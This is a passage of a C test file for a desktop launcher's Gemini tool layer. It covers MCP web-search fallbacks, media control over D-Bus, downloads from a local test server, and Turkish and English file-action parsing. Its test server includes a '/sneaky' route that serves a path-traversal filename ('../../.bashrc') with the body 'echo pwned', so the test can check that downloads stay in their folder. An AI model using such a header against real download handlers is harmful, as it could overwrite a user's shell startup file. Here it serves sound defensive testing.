// SPDX-License-Identifier: MIT
// Test of Gemini's tools (src/tools.c) without a window: a handler of its own
// answers the cards as each case says. It works in a home folder of its own
// under /tmp, and installs or uninstalls nothing: the software cases only ask
// pacman questions it refuses. Build with cmake -DRUN7_TESTS=ON.

#include "../src/tools.h"
#include "../src/apps.h"
#include "../src/json.h"
#include "../src/jobs.h"
#include "../src/local.h"
#include "../src/settings.h"

#include <cairo.h>
#include <cairo-pdf.h>
#include <gio/gio.h>
#include <glib/gstdio.h>
#include <math.h>
#include <stdio.h>
#include <string.h>

typedef enum
{
    NO_CARD,  // the tool must not ask
    ALLOW,
    CANCEL,
} Answer;

static struct
{
    GMainLoop *loop;
    JsonObject *result;
    bool asked;
    DangerLevel level;
    char *title, *warning, *detail;
    Answer answer;
    GString *activities;
    GString *sources;   // "S title url" and "Q query url" lines
    GString *research;  // "search|page what [url] · via · ok|why" lines
} t;

// The web, as gemini.c would reach it: the reply set for the next question
static struct
{
    int asked;
    WebKind kind;
    char *prompt;
    WebOutcome outcome;
    const char *body;
    gint64 retry_at;
} web;

typedef struct
{
    WebReply reply;
    void *data;
} Pending;

static gboolean web_reply_later(gpointer data)
{
    Pending *p = data;
    WebAnswer answer = { web.outcome, web.outcome == WEB_OK ? web.body : NULL, web.outcome == WEB_OK ? NULL : "refused", web.retry_at };
    p->reply(&answer, p->data);
    g_free(p);
    return G_SOURCE_REMOVE;
}

static void fake_web(WebKind kind, const char *prompt, WebReply reply, void *data)
{
    web.asked++;
    web.kind = kind;
    g_free(web.prompt);
    web.prompt = g_strdup(prompt);
    Pending *p = g_new(Pending, 1);
    p->reply = reply;
    p->data = data;
    g_idle_add(web_reply_later, p);
}

static void web_replies(WebOutcome outcome, const char *body, gint64 retry_at)
{
    web.outcome = outcome;
    web.body = body;
    web.retry_at = retry_at;
}

static int failed, total;

static void check(bool ok, const char *what)
{
    total++;
    if (!ok)
    {
        failed++;
        printf("FAIL %s\n", what);
    }
}

static void on_activity(const char *text, const char *icon, void *data)
{
    g_string_append_printf(t.activities, "%s\n", text);
}

static gboolean answer_later(gpointer data)
{
    tools_answer(t.answer == ALLOW);
    return G_SOURCE_REMOVE;
}

static void on_ask(DangerLevel level, const char *title, const char *warning, const char *detail, void *data)
{
    t.asked = true;
    t.level = level;
    t.title = g_strdup(title);
    t.warning = g_strdup(warning ? warning : "");
    t.detail = g_strdup(detail ? detail : "");
    if (t.answer == NO_CARD)
        printf("  unexpected card: %s %s | %s\n", title, detail, warning ? warning : "");
    g_idle_add(answer_later, NULL);
}

static bool on_run(const Result *r, void *data)
{
    return true;
}

static void on_source(const char *title, const char *query, const char *url, void *data)
{
    g_string_append_printf(t.sources, "%s %s %s\n", query ? "Q" : "S", query ? query : title, url);
}

static void on_research(const char *what, const char *url, const char *via, bool page, const char *failed, void *data)
{
    g_string_append_printf(t.research, "%s %s%s%s · %s · %s\n", page ? "page" : "search", what, url ? " " : "", url ? url : "", via,
                           failed ? failed : "ok");
}

// launch_app's program, as ui.c would start it: here only noted
static struct
{
    int count;
    char *file, *uris;  // the URIs a line each
} launched;

static bool on_launch(const char *desktop_file, const char *const *uris, void *data)
{
    launched.count++;
    g_free(launched.file);
    launched.file = g_strdup(desktop_file);
    g_free(launched.uris);
    launched.uris = uris ? g_strjoinv("\n", (char **)uris) : g_strdup("");
    return true;
}

static const ToolsHandler Handler = { on_activity, on_ask, on_run, on_source, on_research, on_launch };

static bool declared(const char *name)
{
    JsonArray *list = tools_declarations();
    bool found = false;
    for (guint i = 0; i < json_array_get_length(list); ++i)
        found |= strcmp(string_member(object_at(list, i), "name", ""), name) == 0;
    json_array_unref(list);
    return found;
}

static void done(JsonObject *result, void *data)
{
    t.result = result;
    g_main_loop_quit(t.loop);
}

static gboolean too_long(gpointer data)
{
    printf("  the tool never finished\n");
    g_main_loop_quit(t.loop);
    return G_SOURCE_REMOVE;
}

// Runs a tool with JSON arguments, answering a card as told
static JsonObject *call_args(const char *name, JsonObject *args, Answer answer, bool local)
{
    g_clear_pointer(&t.result, json_object_unref);
    g_clear_pointer(&t.title, g_free);
    g_clear_pointer(&t.warning, g_free);
    g_clear_pointer(&t.detail, g_free);
    t.asked = false;
    t.level = DANGER_NONE;
    t.answer = answer;
    g_string_truncate(t.activities, 0);
    g_string_truncate(t.sources, 0);
    g_string_truncate(t.research, 0);
    if (local)
        tools_execute_local(name, args, done, NULL);
    else
        tools_execute(name, args, done, NULL);
    if (!t.result)
    {
        guint guard = g_timeout_add_seconds(60, too_long, NULL);
        g_main_loop_run(t.loop);
        g_source_remove(guard);
    }
    if (answer != NO_CARD && !t.asked)
        printf("  %s asked nothing\n", name);
    return t.result;
}

static JsonObject *call(const char *name, const char *arguments, Answer answer)
{
    g_autoptr(JsonParser) parser = json_parser_new();
    return call_args(name, parse_object(parser, arguments, -1), answer, false);
}

static JsonObject *local_call(const char *name, const char *arguments, Answer answer)
{
    g_autoptr(JsonParser) parser = json_parser_new();
    return call_args(name, parse_object(parser, arguments, -1), answer, true);
}

static bool has_error(JsonObject *o)
{
    return o && json_object_has_member(o, "error");
}

static void prepared(void *data)
{
    *(bool *)data = true;
    g_main_loop_quit(t.loop);
}

// With tests/mcp-mock.py's server as [MCP mock] (see tests/mcp-test.c):
// the MCP servers' tools come first, Google's refusal sends Gemini to them,
// and each call is a step of the question's research
static void mcp_round_trip(void)
{
    bool ready = false;
    tools_forget();
    tools_set_web(fake_web);
    tools_prepare(prepared, &ready);
    if (!ready)
        g_main_loop_run(t.loop);
    check(ready && declared("mock_web_search") && declared("mock_fetch"), "the mock MCP server's tools are offered");
    g_autofree char *search = tools_web_names(true);
    g_autofree char *page = tools_web_names(false);
    check(search && g_str_has_prefix(search, "mock_web_search") && g_str_has_suffix(search, ", web_search"),
          "the MCP servers' search tools are named before Google's");
    check(page && g_str_has_prefix(page, "mock_fetch") && g_str_has_suffix(page, ", read_page"), "and their page tools");

    // Google refuses search: Gemini is sent to the MCP servers, the user is not told it cannot search
    gint64 now = g_get_real_time() / G_USEC_PER_SEC;
    web_replies(WEB_NOT_ALLOWED, NULL, now + 3600);
    JsonObject *o = call("web_search", "{\"query\": \"ada lovelace kimdir\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "Search with mock_web_search") && !t.activities->len,
          "a refused Google search sends Gemini to the MCP search tools, and tells the user nothing more");
    check(strcmp(t.research->str, "search ada lovelace kimdir · Google · not in this API key's plan\n") == 0, "the research shows the refusal");
    g_clear_pointer(&search, g_free);
    search = tools_web_names(true);
    check(search && strcmp(search, "mock_web_search") == 0, "Google's search is not offered while it refuses");
    web_replies(WEB_NOT_ALLOWED, NULL, now + 3600);
    o = call("read_page", "{\"url\": \"https://example.org/\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "Read it with mock_fetch") && !t.activities->len,
          "a refused Google page read sends Gemini to the MCP page tools");

    // A search, a page, a few queries at once (as Parallel sends them), failures
    o = call("mock_web_search", "{\"query\": \"dolar kaç TL\"}", NO_CARD);
    check(o && !has_error(o) && strstr(string_member(o, "content", ""), "dolar kaç TL")
              && strcmp(t.research->str, "search dolar kaç TL · mock (127.0.0.1) · ok\n") == 0,
          "an MCP search is a step of the research, with the server");
    check(strstr(t.sources->str, "S A https://a.example.com/") && strstr(t.sources->str, "S B https://b.example.com/"),
          "what it found goes to the chat as sources");
    o = call("mock_fetch", "{\"url\": \"https://kde.org/\"}", NO_CARD);
    check(o && !has_error(o) && strcmp(t.research->str, "page kde.org https://kde.org/ · mock (127.0.0.1) · ok\n") == 0,
          "an MCP page read is a step with the page's address");
    o = call("mock_web_search", "{\"objective\": \"who\", \"search_queries\": [\"linus kimdir\", \"\", \"linus torvalds\"]}", NO_CARD);
    check(o && !has_error(o) && strcmp(t.research->str, "search linus kimdir · linus torvalds · mock (127.0.0.1) · ok\n") == 0,
          "a search with a few queries shows them all");
    o = call("mock_web_search", "{\"query\": \"error please\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "Try another of the web tools: mock_web_search")
              && strcmp(t.research->str, "search error please · mock (127.0.0.1) · it did not answer\n") == 0,
          "a failed MCP search is a failed step; Gemini is told to try another tool");
    o = call("mock_web_search", "{\"query\": \"limit\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "No other web tool")
              && strstr(t.research->str, "search limit · mock (127.0.0.1) · it does not answer now"),
          "a rate limited server rests; with Google refusing too, no search is left");
}

// A media player of the test's own on a private session bus (MPRIS), with
// RUN7_MPRIS_MOCK set under dbus-run-session. It answers on a thread and a
// connection of its own: the media tool asks with blocking calls
static struct
{
    GMutex lock;
    GCond cond;
    bool started, ready;
    GMainLoop *loop;
    char *last;  // the last method called, with its arguments
    double volume;
} mock = { .volume = 0.5 };

static const char MprisXml[] =
    "<node><interface name='org.mpris.MediaPlayer2'><property name='Identity' type='s' access='read'/></interface>"
    "<interface name='org.mpris.MediaPlayer2.Player'><method name='Play'/><method name='Pause'/><method name='PlayPause'/>"
    "<method name='Next'/><method name='Previous'/><method name='Stop'/>"
    "<method name='Seek'><arg name='Offset' type='x' direction='in'/></method>"
    "<method name='OpenUri'><arg name='Uri' type='s' direction='in'/></method>"
    "<property name='PlaybackStatus' type='s' access='read'/><property name='Metadata' type='a{sv}' access='read'/>"
    "<property name='Position' type='x' access='read'/><property name='Volume' type='d' access='readwrite'/></interface></node>";

static void mock_call(GDBusConnection *bus, const char *sender, const char *path, const char *interface, const char *method,
                      GVariant *parameters, GDBusMethodInvocation *invocation, gpointer data)
{
    g_autofree char *args = g_variant_print(parameters, FALSE);
    g_mutex_lock(&mock.lock);
    g_free(mock.last);
    mock.last = g_strconcat(method, args, NULL);
    g_mutex_unlock(&mock.lock);
    g_dbus_method_invocation_return_value(invocation, NULL);
}

static GVariant *mock_get(GDBusConnection *bus, const char *sender, const char *path, const char *interface, const char *name,
                          GError **error, gpointer data)
{
    if (strcmp(name, "Identity") == 0)
        return g_variant_new_string("Mock Player");
    if (strcmp(name, "PlaybackStatus") == 0)
        return g_variant_new_string("Playing");
    if (strcmp(name, "Position") == 0)
        return g_variant_new_int64(42 * G_USEC_PER_SEC);
    if (strcmp(name, "Volume") == 0)
        return g_variant_new_double(mock.volume);
    GVariantBuilder b;
    g_variant_builder_init(&b, G_VARIANT_TYPE_VARDICT);
    const char *artists[] = { "Tester", NULL };
    g_variant_builder_add(&b, "{sv}", "xesam:title", g_variant_new_string("Test Song"));
    g_variant_builder_add(&b, "{sv}", "xesam:artist", g_variant_new_strv(artists, -1));
    g_variant_builder_add(&b, "{sv}", "mpris:length", g_variant_new_int64(180 * G_USEC_PER_SEC));
    return g_variant_builder_end(&b);
}

static gboolean mock_set(GDBusConnection *bus, const char *sender, const char *path, const char *interface, const char *name,
                         GVariant *value, GError **error, gpointer data)
{
    mock.volume = g_variant_get_double(value);
    return TRUE;
}

static gpointer mock_thread(gpointer data)
{
    static const GDBusInterfaceVTable Vtable = { mock_call, mock_get, mock_set };
    GMainContext *context = g_main_context_new();
    g_main_context_push_thread_default(context);
    GMainLoop *loop = g_main_loop_new(context, FALSE);
    g_autofree char *address = g_dbus_address_get_for_bus_sync(G_BUS_TYPE_SESSION, NULL, NULL);
    GDBusConnection *bus = address ? g_dbus_connection_new_for_address_sync(
                                         address, G_DBUS_CONNECTION_FLAGS_AUTHENTICATION_CLIENT | G_DBUS_CONNECTION_FLAGS_MESSAGE_BUS_CONNECTION,
                                         NULL, NULL, NULL)
                                   : NULL;
    GDBusNodeInfo *info = g_dbus_node_info_new_for_xml(MprisXml, NULL);
    guint ids[2] = { 0, 0 };
    bool ready = false;
    if (bus)
    {
        for (int i = 0; i < 2; ++i)
            ids[i] = g_dbus_connection_register_object(bus, "/org/mpris/MediaPlayer2", info->interfaces[i], &Vtable, NULL, NULL, NULL);
        GVariant *reply = g_dbus_connection_call_sync(bus, "org.freedesktop.DBus", "/org/freedesktop/DBus", "org.freedesktop.DBus",
                                                      "RequestName", g_variant_new("(su)", "org.mpris.MediaPlayer2.run7mock", 4),
                                                      G_VARIANT_TYPE("(u)"), G_DBUS_CALL_FLAGS_NONE, -1, NULL, NULL);
        ready = reply != NULL;
        if (reply)
            g_variant_unref(reply);
    }
    g_mutex_lock(&mock.lock);
    mock.loop = loop;
    mock.ready = ready;
    mock.started = true;
    g_cond_signal(&mock.cond);
    g_mutex_unlock(&mock.lock);
    if (ready)
        g_main_loop_run(loop);
    for (int i = 0; i < 2; ++i)
    {
        if (ids[i])
            g_dbus_connection_unregister_object(bus, ids[i]);
    }
    if (bus)
    {
        g_dbus_connection_close_sync(bus, NULL, NULL);
        g_object_unref(bus);
    }
    g_dbus_node_info_unref(info);
    g_main_loop_unref(loop);
    g_main_context_pop_thread_default(context);
    g_main_context_unref(context);
    return NULL;
}

static bool mock_called(const char *prefix)
{
    g_mutex_lock(&mock.lock);
    bool ok = mock.last && g_str_has_prefix(mock.last, prefix);
    if (!ok)
        printf("  the player got %s\n", mock.last ? mock.last : "nothing");
    g_mutex_unlock(&mock.lock);
    return ok;
}

static void mpris_round_trip(void)
{
    GThread *thread = g_thread_new("mpris-mock", mock_thread, NULL);
    g_mutex_lock(&mock.lock);
    while (!mock.started)
        g_cond_wait(&mock.cond, &mock.lock);
    bool ready = mock.ready;
    g_mutex_unlock(&mock.lock);
    check(ready, "the mock player is on the bus");
    if (ready)
    {
        JsonObject *o = call("media", "{\"action\": \"list\"}", NO_CARD);
        JsonObject *p = object_at(array_member(o, "players"), 0);
        check(p && strcmp(string_member(p, "player", ""), "Mock Player") == 0 && strcmp(string_member(p, "title", ""), "Test Song") == 0
                  && strcmp(string_member(p, "artist", ""), "Tester") == 0 && strcmp(string_member(p, "status", ""), "Playing") == 0
                  && json_object_get_int_member(p, "position_s") == 42 && json_object_get_int_member(p, "length_s") == 180
                  && json_object_get_int_member(p, "volume") == 50,
              "media lists the player and what it plays");
        o = call("media", "{\"action\": \"pause\"}", NO_CARD);
        check(o && !has_error(o) && mock_called("Pause") && strstr(t.activities->str, "Paused Mock Player"), "media pauses the player");
        o = call("media", "{\"action\": \"volume\", \"value\": 30, \"player\": \"mock\"}", NO_CARD);
        check(o && !has_error(o) && fabs(mock.volume - 0.3) < 1e-9 && strstr(t.activities->str, "Volume of Mock Player set to 30%"),
              "media sets the volume");
        o = call("media", "{\"action\": \"seek\", \"value\": -10}", NO_CARD);
        check(o && !has_error(o) && mock_called("Seek(-10000000"), "media seeks back");
        o = call("media", "{\"action\": \"open_uri\", \"uri\": \"notes.txt\"}", NO_CARD);
        check(o && !has_error(o) && mock_called("OpenUri('file:///"), "media opens a file in the player");
        o = call("media", "{\"action\": \"next\", \"player\": \"zzqqxx\"}", NO_CARD);
        check(has_error(o) && strstr(string_member(o, "error", ""), "No running player matches"), "a player that is not running is not used");
    }
    g_mutex_lock(&mock.lock);
    GMainLoop *loop = mock.loop;
    g_mutex_unlock(&mock.lock);
    if (ready)
        g_main_loop_quit(loop);
    g_thread_join(thread);
    g_clear_pointer(&mock.last, g_free);
}

static char *at(const char *home, const char *path)
{
    return g_build_filename(home, path, NULL);
}

static void put(const char *home, const char *path, const char *text)
{
    g_autofree char *full = at(home, path);
    g_autofree char *folder = g_path_get_dirname(full);
    g_mkdir_with_parents(folder, 0700);
    g_file_set_contents(full, text, -1, NULL);
}

static bool there(const char *home, const char *path)
{
    g_autofree char *full = at(home, path);
    return g_file_test(full, G_FILE_TEST_EXISTS);
}

// --- download, from a small web server of the test's own on 127.0.0.1

static gboolean serve(GThreadedSocketService *service, GSocketConnection *connection, GObject *source, gpointer data)
{
    GInputStream *in = g_io_stream_get_input_stream(G_IO_STREAM(connection));
    GOutputStream *out = g_io_stream_get_output_stream(G_IO_STREAM(connection));
    g_autoptr(GDataInputStream) lines = g_data_input_stream_new(in);
    g_filter_input_stream_set_close_base_stream(G_FILTER_INPUT_STREAM(lines), FALSE);
    g_data_input_stream_set_newline_type(lines, G_DATA_STREAM_NEWLINE_TYPE_CR_LF);
    g_autofree char *request = g_data_input_stream_read_line(lines, NULL, NULL, NULL);
    for (;;)
    {
        g_autofree char *header = g_data_input_stream_read_line(lines, NULL, NULL, NULL);
        if (!header || !*header)
            break;
    }
    char path[256] = "";
    if (request)
        sscanf(request, "GET %255s", path);
    const char *status = "200 OK", *type = "text/plain", *extra = "", *body = "missing";
    if (strcmp(path, "/files/report.pdf") == 0)
        type = "application/pdf", body = "%PDF-1.4 test";
    else if (strcmp(path, "/named") == 0)
        extra = "Content-Disposition: attachment; filename*=UTF-8''%C3%B6zet.txt; filename=\"ozet.txt\"\r\n", body = "summary";
    else if (strcmp(path, "/sneaky") == 0)
        extra = "Content-Disposition: attachment; filename=\"../../.bashrc\"\r\n", body = "echo pwned";
    else if (strcmp(path, "/moved") == 0)
        status = "302 Found", extra = "Location: /files/report.pdf\r\n", body = "";
    else if (strcmp(path, "/") == 0)
        type = "text/html", body = "<html></html>";
    else
        status = "404 Not Found";
    g_autofree char *reply = g_strdup_printf("HTTP/1.1 %s\r\nContent-Type: %s\r\nContent-Length: %zu\r\n%sConnection: close\r\n\r\n%s", status,
                                             type, strlen(body), extra, body);
    g_output_stream_write_all(out, reply, strlen(reply), NULL, NULL, NULL);
    return FALSE;
}

static guint16 start_server(void)
{
    GSocketService *service = g_threaded_socket_service_new(4);
    g_autoptr(GInetAddress) loopback = g_inet_address_new_loopback(G_SOCKET_FAMILY_IPV4);
    g_autoptr(GSocketAddress) address = g_inet_socket_address_new(loopback, 0);
    g_autoptr(GSocketAddress) bound = NULL;
    if (!g_socket_listener_add_address(G_SOCKET_LISTENER(service), address, G_SOCKET_TYPE_STREAM, G_SOCKET_PROTOCOL_TCP, NULL, &bound, NULL))
        return 0;
    g_signal_connect(service, "run", G_CALLBACK(serve), NULL);
    g_socket_service_start(service);
    return g_inet_socket_address_get_port(G_INET_SOCKET_ADDRESS(bound));
}

// Run7's own folders a download left in Downloads
static bool leftovers(const char *folder)
{
    GDir *dir = g_dir_open(folder, 0, NULL);
    const char *name;
    bool found = false;
    while (dir && (name = g_dir_read_name(dir)))
        found |= g_str_has_prefix(name, ".run7-download-");
    if (dir)
        g_dir_close(dir);
    return found;
}

static JsonObject *download(const char *base, const char *path, const char *file_name)
{
    g_autofree char *args = file_name ? g_strdup_printf("{\"url\": \"%s%s\", \"file_name\": \"%s\"}", base, path, file_name)
                                      : g_strdup_printf("{\"url\": \"%s%s\"}", base, path);
    return call("download", args, NO_CARD);
}

static bool holds(const char *folder, const char *name, const char *text)
{
    g_autofree char *path = g_build_filename(folder, name, NULL);
    g_autofree char *content = NULL;
    return g_file_get_contents(path, &content, NULL, NULL) && strcmp(content, text) == 0;
}

static void draw_fixture(const char *path, bool pdf)
{
    cairo_surface_t *surface = pdf ? cairo_pdf_surface_create(path, 850, 220) :
        cairo_image_surface_create(CAIRO_FORMAT_RGB24, 850, 220);
    cairo_t *cr = cairo_create(surface);
    cairo_set_source_rgb(cr, 1, 1, 1);
    cairo_paint(cr);
    cairo_select_font_face(cr, "DejaVu Sans", CAIRO_FONT_SLANT_NORMAL, CAIRO_FONT_WEIGHT_BOLD);
    cairo_set_font_size(cr, 76);
    cairo_set_source_rgb(cr, 0, 0, 0);
    cairo_move_to(cr, 34, 128);
    cairo_show_text(cr, "RUN7 52 FILES");
    if (pdf)
        cairo_show_page(cr);
    else
        cairo_surface_write_to_png(surface, path);
    cairo_destroy(cr);
    cairo_surface_destroy(surface);
}

static void local_actions(const char *home)
{
    g_autoptr(LocalAction) create = local_action_parse("Burada 52 tane sa.txt oluştur");
    check(create && g_str_equal(create->tool, "create_files") && json_object_get_int_member(create->args, "count") == 52 &&
        g_str_equal(string_member(create->args, "name", ""), "sa.txt"), "the Turkish command parses a file name and exact count");
    if (create)
    {
        put(home, "offline/.keep", "");
        json_object_set_string_member(create->args, "folder", "offline");
        JsonObject *o = call_args(create->tool, create->args, ALLOW, true);
        check(o && json_object_get_int_member(o, "created") == 52 && t.asked && there(home, "offline/sa (52).txt"),
            "a Turkish bulk command finishes on the local tool path");
    }
    g_autoptr(LocalAction) nested = local_action_parse("Test klasörü oluştur ve içine 100 tane dosya oluştur");
    check(nested && g_str_equal(nested->tool, "create_files") &&
        g_str_equal(string_member(nested->args, "into", ""), "Test") &&
        json_object_get_int_member(nested->args, "count") == 100 &&
        g_str_equal(string_member(nested->args, "name", ""), "dosya"),
        "a folder plus files command names the folder, count and file name");
    if (nested)
    {
        json_object_set_string_member(nested->args, "folder", "offline");
        JsonObject *o = call_args(nested->tool, nested->args, ALLOW, true);
        check(o && json_object_get_int_member(o, "created") == 100 && there(home, "offline/Test/dosya (100)") &&
            !there(home, "offline/dosya"), "the files land inside the new folder, not outside it");
    }
    g_autoptr(LocalAction) folderonly = local_action_parse("Deneme klasörü oluştur");
    check(folderonly && g_str_equal(string_member(folderonly->args, "kind", ""), "folder") &&
        g_str_equal(string_member(folderonly->args, "name", ""), "Deneme") &&
        json_object_get_int_member(folderonly->args, "count") == 1,
        "a folder command alone makes a folder, not a file");
    if (folderonly)
    {
        json_object_set_string_member(folderonly->args, "folder", "offline");
        JsonObject *o = call_args(folderonly->tool, folderonly->args, ALLOW, true);
        check(o && json_object_get_int_member(o, "created") == 1 && there(home, "offline/Deneme"),
            "the folder command creates the folder in place");
    }
    g_autoptr(LocalAction) counted = local_action_parse("1 tane Sayaç klasör oluştur");
    check(counted && g_str_equal(string_member(counted->args, "kind", ""), "folder") &&
        g_str_equal(string_member(counted->args, "name", ""), "Sayaç"),
        "a counted folder command trims the folder word from the name");
    g_autoptr(LocalAction) english = local_action_parse("create folder Reports and put 3 notes inside it");
    check(english && g_str_equal(string_member(english->args, "into", ""), "Reports") &&
        json_object_get_int_member(english->args, "count") == 3 &&
        g_str_equal(string_member(english->args, "name", ""), "notes"),
        "the English folder plus files command parses the same way");
    g_autoptr(LocalAction) recent = local_action_parse("Son 7 günde indirdiğim PDF’leri bul");
    check(recent && json_object_get_int_member(recent->args, "days") == 7, "the Turkish downloads query sets the date filter");
    g_autoptr(LocalAction) actions = local_action_parse("Seçili görselleri 1280 piksele küçült");
    check(actions && json_object_get_int_member(actions->args, "width") == 1280, "the Turkish resize command sets its width");
    g_autoptr(LocalAction) invalid = local_action_parse("> touch unrelated.txt");
    check(!invalid, "shell commands remain separate from local actions");

    put(home, "local-batch/first.txt", "first");
    put(home, "local-batch/second.txt", "second");
    put(home, "local-batch/tatil-002.txt", "occupied");
    JsonObject *o = local_call("batch_rename",
        "{\"pattern\":\"tatil-001.txt\",\"paths\":[\"local-batch/first.txt\",\"local-batch/second.txt\"]}", ALLOW);
    check(o && t.asked && json_object_get_int_member(o, "completed") == 1 &&
        json_object_get_int_member(o, "failed") == 1 && holds(home, "local-batch/tatil-002.txt", "occupied"),
        "batch renaming previews the mapping and preserves an occupied destination");
    g_autoptr(JsonObject) retry = o && object_member(o, "retry") ? json_object_ref(object_member(o, "retry")) : NULL;
    g_autofree char *conflict = at(home, "local-batch/tatil-002.txt");
    g_unlink(conflict);
    if (retry)
        o = call_args("batch_rename", retry, ALLOW, true);
    check(retry && o && json_object_get_int_member(o, "completed") == 1 && holds(home, "local-batch/tatil-002.txt", "second"),
        "retry preserves the failed item's original mapping");
    o = local_call("undo_files", "{}", ALLOW);
    check(o && json_object_get_int_member(o, "undone") == 1 && holds(home, "local-batch/second.txt", "second"),
        "a single retry can be undone");

    o = local_call("workspace_save", "{\"definition\":\"Deneme | local-batch | https://example.org/\"}", NO_CARD);
    check(o && bool_member(o, "saved", false), "a workspace is saved using the focused folder tools");
    g_autofree char *workspace = local_workspace_match("deneme");
    check(g_strcmp0(workspace, "Deneme") == 0, "a saved workspace can be found by name");
    o = local_call("workspace_list", "{}", NO_CARD);
    check(o && g_strcmp0(string_at(array_member(o, "workspaces"), 0, ""), "Deneme") == 0, "saved workspaces are listed");

    g_autofree char *image = at(home, "local-batch/test.png");
    draw_fixture(image, false);
    g_autofree char *magick = g_find_program_in_path("magick");
    if (magick)
    {
        o = local_call("resize_images", "{\"width\":320,\"paths\":[\"local-batch/test.png\"]}", ALLOW);
        g_autofree char *output = at(home, "local-batch/test-320px.png");
        cairo_surface_t *png = cairo_image_surface_create_from_png(output);
        check(o && t.asked && !has_error(o) && cairo_image_surface_get_width(png) == 320 && there(home, "local-batch/test.png"),
            "resizing writes a new PNG at the requested width");
        cairo_surface_destroy(png);
    }
    g_autofree char *pdfunite = g_find_program_in_path("pdfunite");
    if (pdfunite)
    {
        g_autofree char *first = at(home, "local-batch/one.pdf");
        g_autofree char *second = at(home, "local-batch/two.pdf");
        draw_fixture(first, true);
        draw_fixture(second, true);
        o = local_call("merge_pdfs", "{\"paths\":[\"local-batch/one.pdf\",\"local-batch/two.pdf\"]}", ALLOW);
        check(o && t.asked && !has_error(o) && json_object_get_int_member(o, "completed") == 2 &&
            there(home, "local-batch/Merged.pdf") && there(home, "local-batch/one.pdf"), "PDF merging creates a separate document");
    }
    g_autofree char *ocr = g_find_program_in_path("tesseract");
    if (ocr)
    {
        o = local_call("ocr_region", "{\"path\":\"local-batch/test.png\",\"copy\":false,\"language\":\"eng\"}", NO_CARD);
        check(o && !has_error(o) && strstr(string_member(o, "ocr_text", ""), "RUN7 52 FILES"),
            "OCR recognizes text on a real image");
    }
    check(!declared("ocr_region") && !declared("shared_summary") && !declared("workspace_open"),
        "OCR, shared tabs and workspace operations stay on the explicit local path");
}

static const Result *search_result_at(Query *query, guint index)
{
    GPtrArray *results = query_results(query);
    return index < results->len ? g_ptr_array_index(results, index) : NULL;
}

static void mock_match(GDBusConnection *bus, const char *sender, const char *path, const char *interface,
                       const char *method, GVariant *parameters, GDBusMethodInvocation *invocation, gpointer data)
{
    GVariantBuilder matches;
    g_variant_builder_init(&matches, G_VARIANT_TYPE("a(sssida{sv})"));
    g_variant_builder_add(&matches, "(sssida{sv})", "item", "Mock window", "window", 90, 0.9, NULL);
    g_dbus_method_invocation_return_value(invocation, g_variant_new("(a(sssida{sv}))", &matches));
}

static void runner_changed(Query *query, void *data)
{
    check(data != NULL, "cancelled searches never notify");
    if (data && !query_pending(query))
        g_main_loop_quit(t.loop);
}

// Called only in a private dbus-run-session. Match the test connection by
// wildcard so the query has to finish ListNames before sending Match.
static void runner_search(const char *home)
{
    static const GDBusInterfaceVTable vtable = { mock_match };
    g_autoptr(GDBusConnection) bus = g_bus_get_sync(G_BUS_TYPE_SESSION, NULL, NULL);
    g_assert_nonnull(bus);
    g_autoptr(GDBusNodeInfo) node = g_dbus_node_info_new_for_xml(
        "<node><interface name='org.kde.krunner1'><method name='Match'><arg type='s' direction='in'/>"
        "<arg type='a(sssida{sv})' direction='out'/></method></interface></node>", NULL);
    guint id = g_dbus_connection_register_object(bus, "/Runner", node->interfaces[0], &vtable, NULL, NULL, NULL);
    g_assert_cmpuint(id, >, 0);
    g_autofree char *plugin = g_strdup_printf("[Desktop Entry]\nName=Test\nX-Plasma-API=DBus\n"
        "X-Plasma-DBusRunner-Service=%s*\nX-Plasma-DBusRunner-Path=/Runner\nX-KDE-PluginInfo-Name=run7mock\n",
        g_dbus_connection_get_unique_name(bus));
    put(home, ".local/share/krunner/dbusplugins/mock.desktop", plugin);
    for (int pass = 0; pass < 2; ++pass)
    {
        // First cancel while connecting, then while listing names on a warm bus.
        query_free(query_new("previous", runner_changed, NULL));
        Query *query = query_new("run7mock", runner_changed, t.loop);
        check(query_pending(query) && query_results(query)->len, "local results while discovery is pending");
        guint timeout = g_timeout_add_seconds(5, too_long, NULL);
        g_main_loop_run(t.loop);
        if (g_main_context_find_source_by_id(NULL, timeout))
            g_source_remove(timeout);
        bool found = false;
        GPtrArray *results = query_results(query);
        for (guint i = 0; i < results->len; ++i)
        {
            const Result *r = g_ptr_array_index(results, i);
            found |= r->kind == KIND_RUNNER && g_str_equal(r->title, "Mock window");
        }
        check(!query_pending(query) && found, "wildcard runner finished and returned a result");
        query_free(query);
    }
    g_dbus_connection_unregister_object(bus, id);
}

static void launcher_favorites(const char *home)
{
    Query *tabs = query_new("", NULL, NULL);
    for (int i = 95; i >= 0; --i)
    {
        g_autofree char *title = g_strdup_printf("Tab %02d", i);
        query_add_tab(tabs, title, title, NULL);
    }
    check(query_results(tabs)->len == 60 && g_str_equal(search_result_at(tabs, 0)->title, "Tab 00") &&
          g_str_equal(search_result_at(tabs, 59)->title, "Tab 59"), "tab batches are sorted before applying the limit");
    query_free(tabs);

    JsonObject *saved = local_call("workflow_save",
        "{\"definition\":\"Faturalar; Arşiv | selection | ~ | copy\"}", NO_CARD);
    check(saved && bool_member(saved, "workflow_saved", false), "the workflow can be saved before pinning it");

    Query *workspaces = query_saved(KIND_WORKSPACE, NULL);
    Query *workflows = query_saved(KIND_WORKFLOW, NULL);
    Query *apps = query_new("Fakeview Picture Viewer", NULL, NULL);
    const Result *workspace = search_result_at(workspaces, 0);
    const Result *workflow = search_result_at(workflows, 0);
    const Result *app = search_result_at(apps, 0);
    check(workspace && workspace->kind == KIND_WORKSPACE && g_str_equal(workspace->target, "open workspace Deneme"),
        "the workspace list offers an executable entry for the saved workspace");
    check(workflow && workflow->kind == KIND_WORKFLOW && g_str_equal(workflow->target, "run workflow Faturalar; Arşiv"),
        "the workflow list runs the saved recipe through the normal action command");
    check(app && app->kind == KIND_APP && g_str_equal(app->id, "app:run7-fake-viewer.desktop"),
        "the app search finds the installed desktop entry");
    check(query_toggle_pin(workspaces, workspace) && query_toggle_pin(apps, app) &&
        query_toggle_pin(workflows, workflow) && result_is_pinned(workflows, workflow),
        "pinning independent search results preserves the other favorites");

    g_autofree char *path = at(home, ".config/run7/run7.conf");
    g_autoptr(GKeyFile) config = g_key_file_new();
